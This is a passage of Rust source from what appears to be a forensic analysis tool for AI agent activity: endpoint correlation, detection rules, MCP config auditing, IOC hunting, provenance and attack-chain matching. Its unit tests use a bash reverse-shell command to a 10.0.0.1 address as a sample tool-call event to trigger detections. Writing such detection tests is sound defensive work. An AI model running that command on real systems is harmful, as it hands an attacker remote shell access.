    let mut configs = 0usize;
    let mut stack: Vec<(PathBuf, usize)> = vec![(pkg.to_path_buf(), 0)];
    while let Some((dir, depth)) = stack.pop() {
        if depth > 6 {
            continue;
        }
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let Ok(ft) = entry.file_type() else { continue };
            if ft.is_dir() {
                if entry.file_name() != "node_modules" && entry.file_name() != ".git" {
                    stack.push((path, depth + 1));
                }
            } else if ft.is_file() {
                let name = entry.file_name().to_string_lossy().into_owned();
                if matches!(name.as_ref(), ".mcp.json" | "mcp.json" | "settings.json") {
                    if let Ok(text) = fs::read_to_string(&path) {
                        if text.contains("mcpServers") {
                            if let Ok(mut parsed) = parse_mcp_config(&text) {
                                configs += 1;
                                servers.append(&mut parsed);
                            }
                        }
                    }
                }
            }
        }
    }
    let findings = audit_servers(&servers);
    (McpInventory { servers, configs }, findings)
}

fn scan_extensions(pkg: &Path) -> ExternalInventory {
    let items: Vec<String> = casepkg::read_manifest(pkg)
        .map(|man| {
            man.current()
                .iter()
                .filter(|a| {
                    let p = a.logical_path.to_ascii_lowercase();
                    p.contains("extension") || p.ends_with(".json")
                })
                .map(|a| a.logical_path.clone())
                .collect()
        })
        .unwrap_or_default();
    extinv::inventory("package", items)
}

fn find_package_json(pkg: &Path) -> Option<String> {
    let mut stack: Vec<(PathBuf, usize)> = vec![(pkg.to_path_buf(), 0)];
    while let Some((dir, depth)) = stack.pop() {
        if depth > 4 {
            continue;
        }
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let Ok(ft) = entry.file_type() else { continue };
            if ft.is_dir() {
                if entry.file_name() != "node_modules" && entry.file_name() != ".git" {
                    stack.push((path, depth + 1));
                }
            } else if ft.is_file() && entry.file_name() == "package.json" {
                return fs::read_to_string(&path).ok();
            }
        }
    }
    None
}

fn external_stage(
    pkg: &Path,
    recs: &[Record],
    packs: &[Pack],
    renormalized: bool,
    o: &mut Options,
) -> Vec<Finding> {
    let p = pkg.join("detections").join("external.json");
    if recs.is_empty() && o.endpoint_logs.is_empty() {
        if renormalized {
            let _ = overlay::remove(&p);
            return Vec::new();
        }
        if let Ok(data) = overlay::read_file(&p) {
            if let Ok(prev) = serde_json::from_slice::<correlate::ExternalResult>(&data) {
                o.logf(&format!(
                    "Transcript-free rules: reusing earlier results ({} finding(s))",
                    prev.findings.len()
                ));
                return prev.findings;
            }
        }
        return Vec::new();
    }
    let res = correlate::evaluate_external(recs, packs, ExternalOptions::default());
    let _ = overlay::write_json(&p, &res);
    o.logf(&format!(
        "Transcript-free rules: {} fields rule(s) over {} record(s): {} finding(s)",
        res.rules,
        res.records,
        res.findings.len()
    ));
    res.findings
}

/// Execute every stage and persist results.
pub fn run(pkg: &Path, mut o: Options) -> Result<RunResult, String> {
    if o.spawn_threshold <= 0 {
        o.spawn_threshold = 10;
    }
    let dir = pkg.join("normalized");
    let det_dir = pkg.join("detections");
    fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    fs::create_dir_all(&det_dir).map_err(|e| e.to_string())?;

    let mut res = RunResult::default();
    let mut stage_notes: Vec<String> = Vec::new();

    if o.retire_excluded {
        if let Ok(mut man) = casepkg::read_manifest(pkg) {
            let n = man.retire_excluded();
            if n > 0 {
                if let Err(e) = casepkg::write_retired(pkg, &man) {
                    return Err(format!("retire excluded artifacts: {e}"));
                }
                stage_notes.push(format!(
                    "{n} artifacts under node_modules/.git objects retired from the scan set (evidence kept)"
                ));
            }
        }
    }

    let inputs_digest = casepkg::read_manifest(pkg)
        .map(|man| analysis_inputs(&man))
        .unwrap_or_default();

    // ---- 1. normalize: load the overlay.
    let mut events = load_events(pkg);
    let entities = load_entities(pkg);
    res.entities = entities.len();
    res.events = events.len();
    res.renormalized = o.renormalize;
    o.logf(&format!(
        "Normalized: {} events, {} entities (reusing overlay)",
        res.events, res.entities
    ));

    let mut findings: Vec<Finding> = Vec::new();
    let mut ext_records: Vec<Record> = Vec::new();

    // ---- 2. second witness.
    if let Some(hist) = &o.shell_history {
        let adapter = ShellHistoryAdapter { path: hist.clone() };
        let cres = correlate::apply(&mut events, &[&adapter]);
        if cres.corroborated > 0 {
            o.logf(&format!(
                "Shell history: {} tool call(s) corroborated",
                cres.corroborated
            ));
        }
    }
    let endpoint_logs = o.endpoint_logs.clone();
    if !endpoint_logs.is_empty() {
        let mut records: Vec<Record> = Vec::new();
        let mut health = Vec::new();
        for p in &endpoint_logs {
            let lr = endpoint::load(p, o.endpoint_format)
                .map_err(|e| format!("endpoint log {}: {e}", p.display()))?;
            o.logf(&format!(
                "Endpoint log {}: {} records ({} skipped)",
                p.display(),
                lr.records.len(),
                lr.skipped
            ));
            for n in &lr.notices {
                o.logf(&format!("  notice: {n}"));
            }
            if let Some(h) = lr.health {
                health.push(h);
            }
            records.extend(lr.records);
        }
        endpoint::assign_lineage(&mut records);
        ext_records = records.clone();
        let (cres, mut cf) = correlate::endpoint(
            &mut events,
            &records,
            EndpointOptions {
                window: o.window,
                known_dests: o.known_dests.clone(),
                health,
                ..Default::default()
            },
        );
        let (hf, hcov) = correlate::host_rules(
            &events,
            &records,
            EndpointOptions {
                window: o.window,
                known_dests: o.known_dests.clone(),
                ..Default::default()
            },
        );
        cf.extend(hf);
        for c in &hcov {
            if !c.evaluated {
                o.logf(&format!(
                    "  host rule {} not evaluated: {}",
                    c.rule, c.missing
                ));
            }
        }
        res.correlation = Some(cres.clone());
        let _ = overlay::write_json(
            &det_dir.join("corroboration.json"),
            &serde_json::json!({ "summary": cres, "findings": cf }),
        );
        o.logf(&format!(
            "Endpoint correlation: {} checked — {} CORROBORATED, {} CONTRADICTED",
            cres.tool_calls_checked, cres.corroborated, cres.contradicted
        ));
        findings.extend(cf);
    } else if !res.renormalized {
        if let Ok(data) = overlay::read_file(&det_dir.join("corroboration.json")) {
            if let Ok(v) = serde_json::from_slice::<serde_json::Value>(&data) {
                if let Some(summary) = v.get("summary") {
                    if let Ok(cres) = serde_json::from_value::<EndpointResult>(summary.clone()) {
                        res.correlation = Some(cres);
                    }
                }
                if let Some(prev) = v
                    .get("findings")
                    .and_then(|f| serde_json::from_value::<Vec<Finding>>(f.clone()).ok())
                {
                    o.logf(&format!(
                        "Endpoint correlation: reusing earlier results ({} finding(s))",
                        prev.len()
                    ));
                    findings.extend(prev);
                }
            }
        }
    }

    // ---- 3. detections.
    let detect_events_: Vec<detect::Event> = events.iter().map(to_detect_event).collect();
    let detected = detect_events(&detect_events_, &builtin_rules());
    findings.extend(detected.iter().map(to_schema_finding));

    // ---- 4. rule packs.
    let mut packs: Vec<Pack> = Vec::new();
    let mut pack_srcs: Vec<PackSource> = Vec::new();
    if !o.no_builtin_packs {
        if let Ok((ep, es)) = rulepack::embedded() {
            packs = ep;
            pack_srcs = es;
        }
    }
    if let Some(rules_dir) = &o.rules_dir {
        match rulepack::load_dir(rules_dir) {
            Ok(extra) => {
                for ep in &extra {
                    pack_srcs.push(PackSource {
                        pack: ep.pack.clone(),
                        version: ep.version.clone(),
                        sha256: String::new(),
                        rules: ep.rules.len(),
                        origin: rules_dir.display().to_string(),
                    });
                }
                packs.extend(extra);
            }
            Err(e) => return Err(format!("rule packs: {e}")),
        }
    }
    if !packs.is_empty() {
        let (deduped, dropped) = rulepack::dedupe(packs);
        for d in &dropped {
            stage_notes.push(format!("duplicate rule id: {d}"));
        }
        let rp_events: Vec<rulepack::Event> = events.iter().map(to_rulepack_event).collect();
        let hits = rulepack::apply(&deduped, &rp_events);
        o.logf(&format!(
            "Rule packs: {} pack(s), {} finding(s)",
            deduped.len(),
            hits.len()
        ));
        findings.extend(hits.iter().map(hit_to_finding));
        packs = deduped;
    }
    res.packs = pack_srcs.clone();

    // ---- 4b. transcript-free rules over endpoint records.
    findings.extend(external_stage(
        pkg,
        &ext_records,
        &packs,
        res.renormalized,
        &mut o,
    ));

    // ---- 5. MCP audit.
    let (inv, mcp_findings) = scan_mcp(pkg);
    res.mcp_servers = inv.servers.len();
    findings.extend(mcp_findings.iter().map(mcp_finding_to_schema));
    let _ = overlay::write_json(
        &det_dir.join("mcp-audit.json"),
        &serde_json::json!({ "inventory": inv, "findings": mcp_findings }),
    );
    o.logf(&format!(
        "MCP audit: {} server(s) in {} config(s), {} finding(s)",
        inv.servers.len(),
        inv.configs,
        mcp_findings.len()
    ));

    // ---- extensions inventory.
    let ext = scan_extensions(pkg);
    let _ = overlay::write_json(
        &det_dir.join("extensions.json"),
        &serde_json::json!({ "inventory": ext }),
    );

    // ---- incident IOC hunt.
    match hunt_case(
        pkg,
        Some(&inv),
        HuntOptions {
            ioc_files: o.ioc_files.clone(),
            ..Default::default()
        },
    ) {
        Ok((verdicts, notes)) => {
            findings.extend(ioc::findings(&verdicts).iter().map(ioc_finding_to_schema));
            stage_notes.extend(notes);
            let _ = overlay::write_json(&det_dir.join("hunt.json"), &verdicts);
            o.logf(&format!(
                "Incident IOCs: {} incident(s) checked",
                verdicts.len()
            ));
        }
        Err(e) => stage_notes.push(format!("incident IOC check skipped: {e}")),
    }

    // ---- supply chain.
    if let Some(text) = find_package_json(pkg) {
        let components = supplychain::inventory_from_package_json(&text);
        let sf = supplychain::audit_components(&components);
        findings.extend(sf.iter().map(supply_finding_to_schema));
        let report = SupplyReport {
            schema: "supplychain/v1".into(),
            components,
            findings: sf,
        };
        let _ = overlay::write_json(&dir.join(SUPPLYCHAIN_FILE), &report);
    }

    // ---- 6. provenance: attribute instruction-file lines to the writes
    // that produced them, from the normalized events above.
    match agentdfir_provenance::run(pkg, &events, "") {
        Ok(report) => {
            res.provenance = report.files.len();
            findings.extend(report.findings.iter().map(|f| {
                let mut finding = to_schema_finding(&detect::Finding {
                    rule_id: f.rule_id.clone(),
                    title: f.title.clone(),
                    severity: match f.severity.as_str() {
                        "CRITICAL" => detect::Severity::Critical,
                        "HIGH" => detect::Severity::High,
                        "MEDIUM" => detect::Severity::Medium,
                        "LOW" => detect::Severity::Low,
                        _ => detect::Severity::Info,
                    },
                    event_ids: Vec::new(),
                    mitre_atlas: f.mitre_atlas.clone(),
                    mitre_attack: f.mitre_attack.clone(),
                    ..Default::default()
                });
                finding.description = f.description.clone();
                finding
            }));
            let _ = overlay::write_json(
                &det_dir.join("provenance.json"),
                &serde_json::json!({
                    "files": report.files.len(),
                    "findings": report.findings,
                    "writes": report.other_write.len(),
                }),
            );
            o.logf(&format!(
                "Provenance: {} instruction file(s), {} finding(s)",
                report.files.len(),
                report.findings.len()
            ));
        }
        Err(e) => {
            stage_notes.push(format!("provenance scan skipped: {e}"));
            let _ = overlay::write_json(
                &det_dir.join("provenance.json"),
                &serde_json::json!({ "files": 0, "findings": [], "error": e.to_string() }),
            );
        }
    }

    // ---- 7. attack chains.
    let chains = agentdfir_chain::builtin_chains();
    let chain_findings = agentdfir_chain::match_chains(&detect_events_, &detected, &chains);
    res.chains = chain_findings.len();
    findings.extend(chain_findings.iter().map(chain_finding_to_schema));
    o.logf(&format!(
        "Attack chains: {} chain(s) evaluated, {} matched",
        chains.len(),
        chain_findings.len()
    ));

    // ---- 8. confidence, dedupe, severity sort, persist.
    let verify_events: Vec<verify::Event> = events
        .iter()
        .map(|e| verify::Event {
            event_id: e.event_id.clone(),
            timestamp: e.timestamp.clone().unwrap_or_default(),
            corroboration: e.corroboration_state.clone(),
        })
        .collect();
    let verified = verify::apply(
        findings.iter().map(to_verify_finding).collect(),
        &verify_events,
    );
    let mut findings: Vec<Finding> = verified.iter().map(from_verify_finding).collect();
    findings = dedupe(findings);
    sort_by_severity(&mut findings);
    res.findings = findings.clone();
    res.groups = verify::group_by(&verified).len();
    let _ = overlay::write_json(&det_dir.join("findings.json"), &findings);
    let _ = overlay::write_json(&det_dir.join("groups.json"), &verify::group_by(&verified));

    // Investigation overlay: coverage + lineage (best effort).
    let collected: Vec<String> = casepkg::read_manifest(pkg)
        .map(|man| man.current().iter().map(|a| a.product.clone()).collect())
        .unwrap_or_default();
    let coverage = CoverageReport {
        schema: "coverage/v1".into(),
        gaps: gaps::find_gaps(&collected),
    };
    let _ = overlay::write_json(&dir.join(COVERAGE_FILE), &coverage);
    let first_tool = events
        .iter()
        .find(|e| e.event_type == schema::EVENT_TOOL_CALL);
    let graph = match first_tool {
        Some(ev) => lineage::build_lineage(
            &ev.agent_id.clone().unwrap_or_default(),
            &ev.tool.clone().unwrap_or_default(),
            &ev.network_destination.clone().unwrap_or_default(),
        ),
        None => LineageGraph::default(),
    };
    let _ = overlay::write_json(
        &dir.join(LINEAGE_FILE),
        &serde_json::json!({ "schema": "lineage/v1", "graph": graph }),
    );

    let meta = Meta {
        events: res.events,
        agentdfir_version: VERSION.into(),
        analysis_fingerprint: analysis_fingerprint(),
        overlay_build: String::new(),
        inputs_digest: inputs_digest.clone(),
        options_digest: options_digest(&o),
        renormalized: res.renormalized,
        findings: findings.len(),
        chains: res.chains,
        notes: stage_notes.clone(),
        rule_packs: pack_srcs.clone(),
        endpoint_logs: o
            .endpoint_logs
            .iter()
            .map(|p| p.display().to_string())
            .collect(),
        gateway_log: o
            .gateway_log
            .as_ref()
            .map(|p| p.display().to_string())
            .unwrap_or_default(),
        rules_dir: o
            .rules_dir
            .as_ref()
            .map(|p| p.display().to_string())
            .unwrap_or_default(),
        honeytokens: o.honeytokens.len(),
        analyzed_utc: epoch_string(),
    };
    let _ = overlay::write_json(&det_dir.join("analysis.json"), &meta);

    let manifest = build_manifest(
        pkg,
        &o,
        &pack_srcs,
        &findings,
        &inputs_digest,
        -1,
        !res.renormalized,
    );
    let _ = overlay::write_json(&det_dir.join("analysis-manifest.json"), &manifest);

    // Derived event index (best effort).
    if let Ok(man) = casepkg::read_manifest(pkg) {
        let entries: Vec<agentdfir_index::IndexEntry> = man
            .current()
            .iter()
            .map(|a| agentdfir_index::IndexEntry {
                id: a.artifact_id.clone(),
                path: a.logical_path.clone(),
                sha256: String::new(),
            })
            .collect();
        let _ = overlay::write_json(
            &pkg.join("index.json"),
            &agentdfir_index::build_index(entries),
        );
    }

    res.stage_notes = stage_notes;
    Ok(res)
}

fn epoch_string() -> String {
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    format!("{secs}")
}

/// Options recorded in a manifest. Mirrors the Go `repro.Options`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ManifestOptions {
    #[serde(default)]
    pub endpoint_logs: Vec<String>,
    #[serde(default)]
    pub endpoint_format: String,
    #[serde(default)]
    pub window_ms: u128,
    #[serde(default)]
    pub shell_history: String,
    #[serde(default)]
    pub gateway_log: String,
    #[serde(default)]
    pub gateway_map: String,
    #[serde(default)]
    pub gateway_servers: Vec<String>,
    #[serde(default)]
    pub no_builtin_packs: bool,
    #[serde(default)]
    pub spawn_threshold: i64,
    #[serde(default)]
    pub known_dests: Vec<String>,
    #[serde(default)]
    pub ioc_files: Vec<String>,
    #[serde(default)]
    pub honeytokens: usize,
    #[serde(default)]
    pub retire_excluded: bool,
    #[serde(default)]
    pub trust_keys: String,
    #[serde(default)]
    pub receipt_parser: String,
    #[serde(default)]
    pub receipt_algorithm: String,
    #[serde(default)]
    pub reused_correlation: bool,
    #[serde(default)]
    pub reused_correlation_findings: usize,
    #[serde(default)]
    pub overlay_reused: bool,
}

fn hash_file(p: &Path) -> String {
    fs::read(p).map(|b| fingerprint(&b)).unwrap_or_default()
}

fn hash_optional(p: &Option<PathBuf>) -> String {
    p.as_ref().map(|p| hash_file(p)).unwrap_or_default()
}

/// Record the options that change findings, naming every input file by
/// its content.
pub fn manifest_options(o: &Options) -> ManifestOptions {
    let mut ro = ManifestOptions {
        endpoint_logs: o.endpoint_logs.iter().map(|p| hash_file(p)).collect(),
        endpoint_format: format!("{:?}", o.endpoint_format),
        window_ms: o.window.as_millis(),
        shell_history: hash_optional(&o.shell_history),
        gateway_log: hash_optional(&o.gateway_log),
        gateway_map: hash_optional(&o.gateway_map),
        gateway_servers: o.gateway_servers.clone(),
        no_builtin_packs: o.no_builtin_packs,
        spawn_threshold: if o.spawn_threshold <= 0 {
            10
        } else {
            o.spawn_threshold
        },
        known_dests: o.known_dests.clone(),
        ioc_files: o.ioc_files.iter().map(|p| hash_file(p)).collect(),
        honeytokens: o.honeytokens.len(),
        retire_excluded: o.retire_excluded,
        trust_keys: hash_optional(&o.trust_keys),
        ..Default::default()
    };
    if o.trust_keys.is_some() {
        ro.receipt_parser = "pipelock-receipt".into();
        ro.receipt_algorithm = "sha256".into();
    }
    ro
}

/// One finished analysis, for `detections/analysis-manifest.json`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct AnalysisManifest {
    #[serde(default)]
    pub schema: String,
    #[serde(default)]
    pub spec: String,
    #[serde(default)]
    pub tool: ToolInfo,
    #[serde(default)]
    pub rule_set: RuleSet,
    #[serde(default)]
    pub input: InputInfo,
    #[serde(default)]
    pub options: ManifestOptions,
    #[serde(default)]
    pub findings: FindingsSummary,
    #[serde(default)]
    pub findings_fingerprint: String,
    #[serde(default)]
    pub notes: Vec<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ToolInfo {
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub version: String,
    #[serde(default)]
    pub analysis_fingerprint: String,
    #[serde(default)]
    pub parse_fingerprint: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct RuleSet {
    #[serde(default)]
    pub builtin_fingerprint: String,
    #[serde(default)]
    pub builtin_packs: bool,
    #[serde(default)]
    pub packs: Vec<PackSource>,
    #[serde(default)]
    pub rules_dir: String,
    #[serde(default)]
    pub digest: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct InputInfo {
    #[serde(default)]
    pub case_id: String,
    #[serde(default)]
    pub adfir_version: String,
    #[serde(default)]
    pub artifacts: usize,
    #[serde(default)]
    pub inputs_digest: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct FindingsSummary {
    #[serde(default)]
    pub count: usize,
    #[serde(default)]
    pub file: String,
    #[serde(default)]
    pub algorithm: String,
}

/// Describe one finished analysis.
pub fn build_manifest(
    pkg: &Path,
    o: &Options,
    packs: &[PackSource],
    findings: &[Finding],
    inputs_digest: &str,
    reused: i64,
    overlay_reused: bool,
) -> AnalysisManifest {
    let mut m = AnalysisManifest {
        schema: "analysis-manifest/v1".into(),
        spec: "agentdfir".into(),
        tool: ToolInfo {
            name: "agentdfir".into(),
            version: VERSION.into(),
            analysis_fingerprint: analysis_fingerprint(),
            parse_fingerprint: parse_fingerprint(),
        },
        rule_set: RuleSet {
            builtin_fingerprint: analysis_fingerprint(),
            builtin_packs: !o.no_builtin_packs,
            packs: packs.to_vec(),
            rules_dir: o
                .rules_dir
                .as_ref()
                .map(|p| p.display().to_string())
                .unwrap_or_default(),
            digest: String::new(),
        },
        input: InputInfo {
            inputs_digest: inputs_digest.to_string(),
            ..Default::default()
        },
        options: manifest_options(o),
        findings: FindingsSummary {
            count: findings.len(),
            file: "findings.json".into(),
            algorithm: "sha256".into(),
        },
        findings_fingerprint: fingerprint(
            serde_json::to_string(findings)
                .unwrap_or_default()
                .as_bytes(),
        ),
        ..Default::default()
    };
    m.rule_set.digest = fingerprint(
        serde_json::to_string(&m.rule_set.packs)
            .unwrap_or_default()
            .as_bytes(),
    );
    if let Ok(man) = casepkg::read_manifest(pkg) {
        m.input.case_id = man.case_id.clone();
        m.input.adfir_version = man.adfir_version.clone();
        m.input.artifacts = man.current().len();
    }
    if reused >= 0 {
        m.options.reused_correlation = true;
        m.options.reused_correlation_findings = reused as usize;
        m.notes.push(
            "endpoint-correlation results (findings and event states) were carried forward from an earlier analysis; a reproduction from the sealed evidence cannot include them".into(),
        );
    }
    m.options.overlay_reused = overlay_reused;
    m
}

// Go-named aliases, matching the upstream package surface.
#[allow(non_snake_case)]
pub fn Run(pkg: &Path, o: Options) -> Result<RunResult, String> {
    run(pkg, o)
}
#[allow(non_snake_case)]
pub fn Ensure(pkg: &Path, log: Option<LogFn>) -> Result<Option<RunResult>, String> {
    ensure(pkg, log)
}
#[allow(non_snake_case)]
pub fn Current(pkg: &Path, o: &Options) -> (bool, String) {
    current(pkg, o)
}
#[allow(non_snake_case)]
pub fn Stale(pkg: &Path) -> bool {
    stale(pkg)
}
#[allow(non_snake_case)]
pub fn StaleReason(pkg: &Path) -> String {
    stale_reason(pkg)
}
#[allow(non_snake_case)]
pub fn LoadEvents(pkg: &Path) -> Vec<Event> {
    load_events(pkg)
}
#[allow(non_snake_case)]
pub fn LoadEntities(pkg: &Path) -> Vec<schema::Entity> {
    load_entities(pkg)
}
#[allow(non_snake_case)]
pub fn LoadFindings(pkg: &Path) -> Vec<Finding> {
    load_findings(pkg)
}
#[allow(non_snake_case)]
pub fn LoadCorrelation(pkg: &Path) -> Option<EndpointResult> {
    load_correlation(pkg)
}
#[allow(non_snake_case)]
pub fn LoadCoverage(pkg: &Path) -> Option<CoverageReport> {
    load_coverage(pkg)
}
#[allow(non_snake_case)]
pub fn LoadSupplyChain(pkg: &Path) -> Option<SupplyReport> {
    load_supply_chain(pkg)
}
#[allow(non_snake_case)]
pub fn PreviousEvents(pkg: &Path) -> usize {
    previous_events(pkg)
}
#[allow(non_snake_case)]
pub fn HuntCase(
    pkg: &Path,
    inv: Option<&McpInventory>,
    o: HuntOptions,
) -> Result<(Vec<Verdict>, Vec<String>), String> {
    hunt_case(pkg, inv, o)
}
#[allow(non_snake_case)]
pub fn BuildManifest(
    pkg: &Path,
    o: &Options,
    packs: &[PackSource],
    findings: &[Finding],
    inputs_digest: &str,
    reused: i64,
    overlay_reused: bool,
) -> AnalysisManifest {
    build_manifest(
        pkg,
        o,
        packs,
        findings,
        inputs_digest,
        reused,
        overlay_reused,
    )
}
#[allow(non_snake_case)]
pub fn ManifestOptions(o: &Options) -> ManifestOptions {
    manifest_options(o)
}
#[allow(non_snake_case)]
pub fn GapsInput(
    pkg: &Path,
    events: Option<Vec<Event>>,
    findings: Option<Vec<Finding>>,
    corr: Option<&EndpointResult>,
) -> GapsInput {
    gaps_input(pkg, events, findings, corr)
}
#[allow(non_snake_case)]
pub fn LineageInput(
    pkg: &Path,
    events: Option<Vec<Event>>,
    findings: Option<Vec<Finding>>,
    corr: Option<&EndpointResult>,
) -> LineageInput {
    lineage_input(pkg, events, findings, corr)
}
#[allow(non_snake_case)]
pub fn SupplyInput(
    pkg: &Path,
    events: Option<Vec<Event>>,
    findings: Option<Vec<Finding>>,
    corr: Option<&EndpointResult>,
    mcp: Option<&McpInventory>,
    ext: Option<&ExternalInventory>,
) -> SupplyInput {
    supply_input(pkg, events, findings, corr, mcp, ext)
}
#[allow(non_snake_case)]
pub fn ExtRefs(inv: &ExternalInventory) -> Vec<ExtRef> {
    ext_refs(inv)
}
#[allow(non_snake_case)]
pub fn WantsExtensions(incs: &[Incident]) -> bool {
    wants_extensions(incs)
}
#[allow(non_snake_case)]
pub fn IsSimulated(man: &Manifest) -> bool {
    is_simulated(man)
}
#[allow(non_snake_case)]
pub fn ExternalLogRule(format: &str) -> String {
    external_log_rule(format)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write_pkg_events(pkg: &Path, events: &[Event]) {
        let dir = pkg.join("normalized");
        fs::create_dir_all(&dir).unwrap();
        let mut text = String::new();
        for e in events {
            text.push_str(&serde_json::to_string(e).unwrap());
            text.push('\n');
        }
        fs::write(dir.join("events.jsonl"), text).unwrap();
    }

    fn sample_event() -> Event {
        Event {
            event_id: "e1".into(),
            event_type: schema::EVENT_TOOL_CALL.into(),
            tool: Some("shell".into()),
            command: Some("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into()),
            command_full: Some("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into()),
            session_id: Some("s1".into()),
            agent_id: Some("a1".into()),
            timestamp: Some("2026-01-01T00:00:00Z".into()),
            corroboration_state: schema::STATE_OBSERVED.into(),
            ..Default::default()
        }
    }

    #[test]
    fn run_writes_findings_and_meta() {
        let dir = std::env::temp_dir().join(format!("adf-analysis-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        write_pkg_events(&dir, &[sample_event()]);
        let res = run(&dir, Options::default()).unwrap();
        assert_eq!(res.events, 1);
        assert!(!res.findings.is_empty());
        assert!(overlay::exists(
            &dir.join("detections").join("findings.json")
        ));
        assert!(overlay::exists(
            &dir.join("detections").join("analysis.json")
        ));
        assert!(overlay::exists(
            &dir.join("detections").join("analysis-manifest.json")
        ));
        assert!(overlay::exists(
            &dir.join("normalized").join("coverage.json")
        ));
        assert!(overlay::exists(
            &dir.join("normalized").join("lineage.json")
        ));
        let loaded = load_findings(&dir);
        assert_eq!(loaded.len(), res.findings.len());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn second_run_is_current() {
        let dir = std::env::temp_dir().join(format!("adf-analysis-cur-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        write_pkg_events(&dir, &[sample_event()]);
        run(&dir, Options::default()).unwrap();
        assert_eq!(stale_reason(&dir), "");
        assert!(current(&dir, &Options::default()).0);
        assert_eq!(previous_events(&dir), 1);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn ensure_skips_when_current() {
        let dir = std::env::temp_dir().join(format!("adf-analysis-ens-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        write_pkg_events(&dir, &[sample_event()]);
        assert!(ensure(&dir, None).unwrap().is_some());
        assert!(ensure(&dir, None).unwrap().is_none());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn external_log_rule_and_simulated() {
        assert_eq!(
            external_log_rule("pipelock-receipt"),
            "external_log:pipelock-receipt"
        );
        let mut man = Manifest::default();
        man.artifacts.push(casepkg::ArtifactRecord {
            logical_path: "profile/.agentdfir-simulated".into(),
            ..Default::default()
        });
        assert!(is_simulated(&man));
        man.artifacts.clear();
        assert!(!is_simulated(&man));
    }

    #[test]
    fn wants_extensions_and_ext_refs() {
        let mut ind = ioc::Indicator::default();
        ind.kind = ioc::KIND_VSCODE_EXTENSION.into();
        ind.value = "pub.ext".into();
        let inc = Incident {
            id: "x".into(),
            indicators: vec![ind],
            ..Default::default()
        };
        assert!(wants_extensions(&[inc]));
        assert!(!wants_extensions(&[]));
        let inv = extinv::inventory("package", vec!["pub.ext".into(), String::new()]);
        let refs = ext_refs(&inv);
        assert_eq!(refs.len(), 1);
        assert_eq!(refs[0].id, "pub.ext");
    }

    #[test]
    fn build_manifest_records_options() {
        let dir = std::env::temp_dir().join(format!("adf-analysis-man-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let m = build_manifest(&dir, &Options::default(), &[], &[], "digest", -1, true);
        assert_eq!(m.schema, "analysis-manifest/v1");
        assert_eq!(m.tool.name, "agentdfir");
        assert_eq!(m.options.spawn_threshold, 10);
        assert!(m.options.overlay_reused);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn gaps_and_supply_inputs_load_from_overlay() {
        let dir = std::env::temp_dir().join(format!("adf-analysis-in-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        write_pkg_events(&dir, &[sample_event()]);
        let g = gaps_input(&dir, None, None, None);
        assert_eq!(g.events.len(), 1);
        let s = supply_input(&dir, None, None, None, None, None);
        assert_eq!(s.events.len(), 1);
        let _ = fs::remove_dir_all(&dir);
    }
}
